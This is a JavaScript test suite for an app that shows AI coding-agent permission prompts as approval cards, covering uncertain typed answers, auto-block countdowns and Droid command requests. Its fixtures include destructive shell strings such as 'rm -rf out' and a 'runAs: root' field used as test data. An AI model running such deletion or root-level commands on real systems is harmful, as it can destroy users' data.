  const { draw } = await openCard();
  const card = draw();
  screen = asking("one");
  click(card);
  await settle();
  assert.equal(enters, 1);
});

test("a question of a bot that starts like one of the app keeps its id", async () => {
  screen = askingFor("Enter plan mode for this?", "one");
  onEnter = () => {};
  const { draw } = await openCard();
  click(draw());
  await settle();
  assert.ok(find(draw(), "question-again"));
});

async function typedAnswer(change, ids = ["one"]) {
  screen = askingFor("Which color?", ...ids);
  const plain = screen;
  screen = () => plain().replace("2. Blue", "2. Type something.");
  const { questions, draw } = await openCard();
  draw();
  const bot = readBot("editor");
  const back = [];
  world.onHc = ([command]) => {
    if (command === "send") change();
  };
  const before = world.onHc;
  world.onHc = (args) => {
    if (args[0] === "keys" && args.includes("down")) screen = () => plain().replace("❯ 1.", "  1.").replace("  2. Blue", "❯ 2. Type something.");
    before(args);
  };
  questions.answer(bot, questions.asked(bot), questions.freeOption(bot), "dark green", cx, () => back.push("again"));
  await settle();
  return { questions, draw, back };
}

test("a typed answer that was sent to a slow screen is not given back to be sent again", async () => {
  const { draw, back } = await typedAnswer(() => {});
  const card = draw();
  assert.deepEqual([back, says(card, "can't tell if your answer arrived"), says(card, "dark green"), Boolean(find(card, "question-again"))], [[], true, true, false]);
  const copied = [];
  press(card, "copy-typed", { ...cx, write_to_clipboard: (text) => copied.push(text) });
  assert.deepEqual(copied, ["dark green"]);
});

test("the notice about a typed answer goes away when the bot goes on", async () => {
  const { draw } = await typedAnswer(() => {});
  screen = askingFor("Which size?", "two");
  await readShown();
  assert.deepEqual([says(draw(), "can't tell if your answer arrived"), says(draw(), "dark green")], [false, false]);
});

test("a typed answer that never left comes back", async () => {
  screen = askingFor("Which color?", "one");
  const plain = screen;
  screen = () => plain().replace("2. Blue", "2. Type something.");
  const { questions, draw } = await openCard();
  draw();
  const bot = readBot("editor");
  const back = [];
  questions.answer(bot, questions.asked(bot), 1, "dark green", cx, () => back.push("again"));
  await settle();
  assert.deepEqual([back, noticeOf(draw()), world.hc.some(([command]) => command === "send")], [["again"], [ignored], false]);
});

test("a typed answer sent to a question that was equal to the next one is not in doubt", async () => {
  const { draw, back } = await typedAnswer(() => {
    const next = askingFor("Which color?", "two");
    screen = () => next().replace("2. Blue", "2. Type something.");
  });
  assert.deepEqual([back, says(draw(), "dark green"), noticeOf(draw())], [[], false, [changed]]);
});

test("an ignored answer to a request without an id doesn't say that the request changed", async () => {
  screen = () => [line, " Trust this folder?", "", "   /work/w", "", " ❯ 1. Yes", "   2. No, exit", "", " Esc to cancel"].join("\n");
  onEnter = () => {};
  const { draw } = await openCard();
  click(draw());
  await settle();
  assert.deepEqual([enters, noticeOf(draw()), Boolean(find(draw(), "question-again")), canClick(draw())], [1, [ignored], false, false]);
  pass(1050);
  assert.ok(canClick(draw()));
});

test("the text of a long question stays where it was when an option is marked", async () => {
  let marked = " ";
  screen = () => [line, "Which ones?", `❯ 1. [${marked}] One`, "  2. [ ] Two", "     Submit"].join("\n");
  onEnter = () => (marked = "✓");
  const { views, draw } = await longCard();
  draw();
  const { scroll } = views.views.get("editor");
  click(draw());
  await settle();
  draw();
  assert.equal(marked, "✓");
  assert.equal(views.views.get("editor").scroll, scroll);
});

const isInDoubt = (card) => says(card, "can't tell if your answer arrived") && says(card, "dark green");

test("a screen that can't be read after the sending leaves the answer in doubt, and not in the field", async () => {
  const { draw, back } = await typedAnswer(() => {
    const { screen: read } = world;
    world.screen = () => {
      world.screen = read;
      throw new Error("no screen");
    };
  });
  assert.deepEqual([back, isInDoubt(draw()), world.notified], [[], true, []]);
});

test("a typed answer stays in doubt with two equal questions open", async () => {
  const { draw, back } = await typedAnswer(() => {}, ["one", "two"]);
  assert.deepEqual([back, isInDoubt(draw())], [[], true]);
});

test("a typed answer stays in doubt when the bot reports the same question again", async () => {
  const { questions, draw } = await typedAnswer(() => {});
  questions.leave(readBot("editor"));
  draw();
  await settle();
  assert.ok(isInDoubt(draw()));
});

test("a typed answer stays in view after a click that the bot doesn't take, and goes away with one that it takes", async () => {
  const { draw } = await typedAnswer(() => {});
  onEnter = () => {};
  click(draw());
  await settle();
  assert.deepEqual([noticeOf(draw()), says(draw(), "dark green")], [[ignored], true]);
  screen = askingFor("Which size?", "two");
  await readShown();
  assert.equal(says(draw(), "dark green"), false);
});

test("text that sits in the terminal keeps the answer in doubt, and the next click is taken", async () => {
  const plain = askingFor("Which color?", "one");
  const { draw } = await typedAnswer(() => (screen = () => plain().replace("❯ 1.", "  1.").replace("  2. Blue", "❯ 2. dark green")));
  await readShown();
  assert.ok(isInDoubt(draw()));
  pass(1050);
  draw();
  world.onHc = ([command, ...rest]) => {
    if (command !== "keys") return;
    if (rest.includes("up")) screen = () => plain().replace("2. Blue", "2. dark green");
    if (rest.includes("enter")) enters += 1;
  };
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

for (const [name, first, second] of [["with ids", "one", "two"], ["without ids", undefined, undefined]]) {
  test(`an equal question that comes after a taken answer doesn't show the text of the first one, ${name}`, async () => {
    const { draw } = await typedAnswer(() => {}, [first]);
    const asked = (id) => askingFor("Which color?", id)().replace("2. Blue", "2. Type something.");
    world.onHc = ([command, ...rest]) => {
      if (command !== "keys") return;
      if (rest.includes("up")) screen = () => asked(first);
      if (!rest.includes("enter")) return;
      let read = 0;
      screen = () => ((read += 1) === 1 ? askingFor("Which size?", second)() : asked(second));
    };
    click(draw());
    await settle();
    assert.ok(says(draw(), "Which color?"));
    assert.equal(says(draw(), "dark green"), false);
  });
}

const colorAsked = (id) => () => askingFor("Which color?", id)().replace("2. Blue", "2. Type something.");

test("the text in doubt doesn't come back on an equal question with another id", async () => {
  const { questions, draw } = await typedAnswer(() => {});
  screen = colorAsked("three");
  screen();
  questions.leave(readBot("editor"));
  draw();
  await settle();
  assert.deepEqual([says(draw(), "Which color?"), says(draw(), "dark green")], [true, false]);
});

for (const [name, first, second] of [["with ids", "one", "two"], ["without ids", undefined, undefined]]) {
  test(`the text in doubt doesn't come back after another question, ${name}`, async () => {
    const { draw } = await typedAnswer(() => {}, [first]);
    screen = askingFor("Which size?", second);
    await readShown();
    screen = colorAsked(first);
    await readShown();
    assert.deepEqual([says(draw(), "Which color?"), says(draw(), "dark green")], [true, false]);
  });
}

test("a click on an equal question with another id says that it changed, without the text in doubt", async () => {
  const { draw } = await typedAnswer(() => {});
  const card = draw();
  world.onHc = ([command, ...rest]) => {
    if (command === "keys" && rest.includes("up")) screen = colorAsked("three");
    if (command === "keys" && rest.includes("enter")) enters += 1;
  };
  click(card);
  await settle();
  assert.deepEqual([enters, noticeOf(draw()), says(draw(), "dark green")], [0, [changed], false]);
});

const close = () => {
  world.bots.editor = "offline";
  world.screen = () => {
    throw new Error("no terminal");
  };
};

test("a terminal that closes during the answer leaves the text in doubt, with one notice", async () => {
  const { draw, back } = await typedAnswer(close);
  draw();
  await readShown();
  await readShown();
  assert.deepEqual([back, answerInDoubt(readBot("editor")), world.notified.map(({ title }) => title)], [[], "dark green", ["Can't tell if editor got your answer"]]);
});

test("a terminal that closes right after the answer leaves the text in doubt, also after a new start", async (context) => {
  context.after(() => (world.addresses = undefined));
  const { draw, back } = await typedAnswer(() => {});
  assert.equal(answerInDoubt(readBot("editor")), null);
  close();
  draw();
  await readShown();
  assert.deepEqual([back, answerInDoubt(readBot("editor")), world.notified.length], [[], "dark green", 1]);
  world.addresses = { editor: "t-new" };
  world.bots.editor = "idle";
  draw();
  await readShown();
  assert.equal(answerInDoubt(readBot("editor")), "dark green");
});

test("a bot that goes on and closes later leaves nothing in doubt, also when its chat isn't open", async () => {
  await typedAnswer(() => {});
  world.bots.editor = "working";
  await readShown();
  close();
  await readShown();
  assert.deepEqual([answerInDoubt(readBot("editor")), world.notified], [null, []]);
});

test("a question that leaves the screen for a moment and comes back with the same id leaves the answer in doubt", async () => {
  const { draw, back } = await typedAnswer(() => {
    const plain = screen;
    let read = 0;
    screen = () => ((read += 1) === 1 ? working : plain());
  });
  assert.deepEqual([back, isInDoubt(draw())], [[], true]);
});

test("the chat shows the text in doubt of a closed terminal until it is dismissed", async () => {
  await typedAnswer(close);
  const cards = () => BotsChat.prototype.doubts(readBot("editor"));
  const [card] = cards();
  const copied = [];
  press(card, "copy-typed", { ...cx, write_to_clipboard: (text) => copied.push(text) });
  assert.deepEqual([says(card, "can't tell if your answer arrived"), copied], [true, ["dark green"]]);
  press(card, "dismiss-typed", cx);
  assert.deepEqual(cards(), []);
});

test("an answer to a new question doesn't take away the text in doubt of the closed terminal", async (context) => {
  context.after(() => (world.addresses = undefined));
  const read = world.screen;
  const { draw } = await typedAnswer(close);
  Object.assign(world, { addresses: { editor: "t-new" }, screen: read });
  world.bots.editor = "blocked";
  screen = askingFor("Which size?", "two");
  world.onHc = ([command, ...rest]) => {
    if (command === "keys" && rest.includes("enter")) screen = () => working;
  };
  draw();
  await settle();
  click(draw());
  await settle();
  assert.equal(answerInDoubt(readBot("editor")), "dark green");
});

for (const status of ["starting", "unknown"]) {
  test(`a terminal that shows as ${status} before it closes leaves the text in doubt`, async () => {
    const { questions } = await typedAnswer(() => {});
    questions.follow({ ...readBot("editor"), status }, cx);
    close();
    assert.equal(answerInDoubt(readBot("editor")), "dark green");
  });
}

test("a new bot with the name of a deleted one doesn't show its text in doubt", async () => {
  await typedAnswer(close);
  assert.equal(answerInDoubt(readBot("editor")), "dark green");
  forgetDraft(answerDraft("editor"), null);
  assert.equal(answerInDoubt(readBot("editor")), null);
});

test("a folder that can't be read doesn't say that the terminal closed", async () => {
  await typedAnswer(close);
  assert.equal(answerInDoubt({ ...readBot("editor"), status: "unknown" }), null);
});

test("the same question in a new terminal doesn't take the text in doubt of the closed one", async (context) => {
  context.after(() => (world.addresses = undefined));
  const read = world.screen;
  const { draw } = await typedAnswer(close);
  Object.assign(world, { addresses: { editor: "t-new" }, screen: read });
  world.bots.editor = "blocked";
  screen = colorAsked("one");
  draw();
  await settle();
  assert.deepEqual([says(draw(), "Which color?"), says(draw(), "dark green"), answerInDoubt(readBot("editor"))], [true, false, "dark green"]);
});

test("a click whose question leaves the screen for a moment is never in doubt", async () => {
  screen = askingFor("Which color?", "one");
  const { draw } = await openCard();
  draw();
  onEnter = () => {
    let read = 0;
    screen = () => ((read += 1) === 1 ? working : askingFor("Which color?", "one")());
  };
  click(draw());
  await settle();
  assert.deepEqual([enters, says(draw(), "Which color?"), says(draw(), "can't tell"), canClick(draw())], [1, true, false, false]);
});

test("the same words with another id after a typed answer are a new question", async () => {
  const { draw } = await typedAnswer(() => {
    let read = 0;
    screen = () => ((read += 1) === 1 ? working : colorAsked("two")());
  });
  assert.deepEqual([says(draw(), "Which color?"), says(draw(), "can't tell"), noticeOf(draw())], [true, false, []]);
});

const savedCountdown = readFileSync(new URL("./screens/countdown.txt", import.meta.url), "utf8");
const countedCommand = "rm -rf out; mkdir out && cp -R src out/a\npython3 - <<'E'\nprint('done')\nE";
const countdownLine = (time) => ` ⚠ Claude Code will automatically block this request in ${time}, to avoid holding up an unattended session`;
const counting = (time) => savedCountdown.replace(countdownLine("1:35"), time ? countdownLine(time) : "");
const savedCommand = () => saveTool(countedCommand, "Bash", { command: countedCommand, description: "Copy the sources and check them" });
const timeOf = (second) => `1:${String(59 - second).padStart(2, "0")}`;

test("a countdown inside the request keeps the card, what was read of it, and the click", async () => {
  savedCommand();
  let second = 0;
  screen = () => counting(timeOf(second));
  Object.assign(measures, { viewport: 100, content: 200, offset: 0 });
  const { draw, questions } = await openCard();
  const first = questions.asked(readBot("editor"));
  measures.offset = 100;
  draw();
  measures.offset = 0;
  await readShown();
  for (second = 1; second < 6; second += 1) {
    pass(1000);
    const drawn = redrawn;
    await readShown();
    const card = draw();
    assert.equal(redrawn, drawn + 1);
    assert.deepEqual([noticeOf(card), canClick(card), texts(find(card, "question-countdown"))], [[], true, [`Claude Code blocks this request in ${timeOf(second)}`]]);
  }
  assert.equal(questions.asked(readBot("editor")), first);
  assert.ok(!texts(find(draw(), "question-text")).join("\n").includes("automatically block"));
  screen = () => counting(timeOf((second += 1) % 50));
  onEnter = () => (screen = () => working);
  click(draw());
  await settle();
  assert.deepEqual([enters, world.notified], [1, []]);
});

test("a countdown that comes late or goes away is not another request", async () => {
  savedCommand();
  let time = null;
  screen = () => counting(time);
  const { draw } = await openCard();
  assert.equal(find(draw(), "question-countdown"), null);
  for (time of ["2:00", null]) {
    pass(1000);
    await readShown();
    assert.deepEqual([noticeOf(draw()), Boolean(find(draw(), "question-countdown"))], [[], Boolean(time)]);
  }
});

test("a click at the end of the countdown answers nothing", async () => {
  savedCommand();
  screen = () => counting("0:01");
  const { draw } = await openCard();
  const card = draw();
  screen = () => working;
  click(card);
  await settle();
  assert.equal(enters, 0);
});

test("another command under the same countdown is another request", async () => {
  savedCommand();
  screen = () => counting("1:30");
  const { draw } = await openCard();
  assert.ok(canClick(draw()));
  const card = draw();
  const other = countedCommand.replace("src out/a", "src out/b");
  saveTool(other, "Bash", { command: other });
  screen = () => counting("1:29").replace("src out/a", "src out/b");
  click(card);
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [0, [changed]]);
});

test("the words of the countdown inside the command are part of the command", () => {
  const command = (time, last = "1:35") => counting(last).replace(" │ E", ` │ E\n${countdownLine(time)}`);
  const [first, second, same] = [command("1:35"), command("1:34"), command("1:35", "1:20")].map(parseQuestion);
  assert.notEqual(first.signature, second.signature);
  assert.equal(first.signature, same.signature);
  assert.ok(first.text.includes(countdownLine("1:35").trim()));
  assert.ok(first.request.inside.includes(countdownLine("1:35").trim()));
  const alone = parseQuestion(command("1:35", null));
  assert.deepEqual([alone.countdown, alone.text.includes(countdownLine("1:35").trim())], [null, true]);
});

test("of two equal lines only the last one is the countdown", () => {
  const { countdown, text } = parseQuestion(savedCountdown.replace(countdownLine("1:35"), `${countdownLine("9:99")}\n${countdownLine("1:35")}`));
  assert.deepEqual([countdown, text.includes("9:99"), text.includes("1:35")], ["1:35", true, false]);
});

test("the card of another request shows its own countdown at once", async () => {
  savedCommand();
  screen = () => counting("1:30");
  const { draw } = await openCard();
  screen = () => counting("1:29");
  await readShown();
  screen = () => counting("2:00").replace("src out/a", "src out/b");
  await readShown();
  assert.deepEqual(texts(find(draw(), "question-countdown")), ["Claude Code blocks this request in 2:00"]);
});

for (const [name, change] of [
  ["with other words", (text) => text.replace("unattended session", "unattended session now")],
  ["with words before it", (text) => text.replace("⚠ Claude", "Also ⚠ Claude")],
  ["with something else in the place of the time", (text) => text.replace("1:35", "rm -rf")],
]) {
  test(`a line like the countdown ${name} stays in the request`, () => {
    const { text, countdown } = parseQuestion(change(savedCountdown));
    assert.deepEqual([countdown, text.includes("automatically block")], [null, true]);
  });
}

test("a countdown that wraps in a narrow terminal is found whole", () => {
  const wrapped = savedCountdown.replace("in 1:35, to avoid", "in\n 1:35, to avoid");
  assert.deepEqual([parseQuestion(wrapped).countdown, parseQuestion(wrapped).signature], ["1:35", parseQuestion(savedCountdown).signature]);
});

test("a typed answer goes out while the countdown runs", async () => {
  savedCommand();
  let second = 0;
  let isMoved = false;
  screen = () => {
    const text = counting(timeOf((second += 1) % 50)).replace("2. No", "2. Type something");
    return isMoved ? text.replace("❯ 1.", "  1.").replace("  2.", "❯ 2.") : text;
  };
  const { draw, questions } = await openCard();
  draw();
  const bot = readBot("editor");
  world.onHc = ([command]) => {
    if (command === "keys") isMoved = true;
    if (command === "send") screen = () => working;
  };
  questions.answer(bot, questions.follow(bot, cx), 1, "Use another folder", cx);
  await settle();
  assert.deepEqual([world.hc.filter(([command]) => command === "send").length, questions.follow(bot, cx)?.typed ?? null], [1, null]);
});

test("the draft of an answer stays when the countdown changes", () => {
  assert.equal(markOf(parseQuestion(counting("1:35"))), markOf(parseQuestion(counting("0:59"))));
});

async function openDroidCard(change = {}) {
  const [folder, programs, path] = [`${world.home}/.factory/sessions/${`${world.home}/botz/editor`.replaceAll("/", "-")}`, `${world.home}/programs`, process.env.PATH];
  world.shared["bots.agents"] = { editor: "droid" };
  [folder, programs].forEach((place) => mkdirSync(place, { recursive: true }));
  const tool = { type: "tool_use", id: "one", name: "Execute", input: { command: "touch made-by-test.txt", summary: "Create a test file", timeout: 60, riskLevel: "medium", ...change } };
  writeFileSync(`${folder}/s.jsonl`, `${JSON.stringify({ type: "message", message: { role: "assistant", content: [tool] } })}\n`);
  writeFileSync(`${programs}/screen`, `\x1b[2J${["Earlier words", "", "", "EXECUTE", "touch made-by-test.txt", "", "Allow this command?", "╭────────╮", "│\x1b[1m Yes, allow │", "│ No, cancel │", "╰────────╯", " ↑↓ navigate   Enter select"].join("\r\n")}`);
  writeFileSync(`${programs}/hc`, `#!/bin/sh\nexec cat "${programs}/screen"\n`);
  chmodSync(`${programs}/hc`, 0o755);
  process.env.PATH = `${programs}:${path}`;
  onEnter = () => writeFileSync(`${programs}/screen`, working);
  return { ...(await openCard()), end: () => (process.env.PATH = path) };
}

test("Droid: the card shows the command, the summary and the risk, and one click approves it", async () => {
  const { draw, end } = await openDroidCard();
  try {
    const card = draw();
    for (const words of ["touch made-by-test.txt", 'Summary written by the bot: "Create a test file"', 'Risk level written by the bot: "medium"']) assert.ok(says(card, words), words);
    click(card);
    await settle();
    assert.equal(enters, 1);
  } finally {
    end();
  }
});

test("Droid: a field that the app doesn't know shows its name and value, without buttons", async () => {
  const { draw, end } = await openDroidCard({ runAs: "root" });
  try {
    const card = draw();
    assert.ok(says(find(card, "question-notice"), 'The app doesn\'t know a part of this request: runAs: "root". Answer in the terminal.'));
    assert.deepEqual([find(card, "option-0"), Boolean(find(card, "question-terminal"))], [null, true]);
  } finally {
    end();
  }
});

test("Droid: a long request can be approved only after it is read to its end", async () => {
  Object.assign(measures, { viewport: 220, content: 460, offset: 0 });
  const { draw, end } = await openDroidCard();
  try {
    assert.deepEqual([canClick(draw(), "option-0"), canClick(draw(), "option-1")], [false, true]);
    measures.offset = 240;
    draw();
    assert.equal(canClick(draw(), "option-0"), true);
  } finally {
    end();
  }
});
